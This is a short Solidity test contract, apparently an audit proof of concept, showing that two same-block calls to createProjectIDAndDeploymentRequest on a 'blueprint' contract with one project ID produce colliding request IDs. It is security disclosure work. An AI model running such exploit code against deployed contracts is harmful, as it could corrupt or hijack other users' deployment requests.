// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L00_r5 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        bytes32 pid = keccak256("same-block-project");
        string memory prop = "base64Proposal";
        string memory urlA = "https://a.example";
        string memory urlB = "https://b.example";

        vm.prank(user);
        bytes32 req1 = blueprint.createProjectIDAndDeploymentRequest(pid, prop, urlA);

        bytes memory data = abi.encodeWithSignature(
            "createProjectIDAndDeploymentRequest(bytes32,string,string)",
            pid,
            prop,
            urlB
        );
        vm.prank(user);
        (bool ok, bytes memory ret) = address(blueprint).call(data);
        assertTrue(ok, "second same-block request reverted");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertEq(req1, req2, "request IDs did not collide");
    }
}
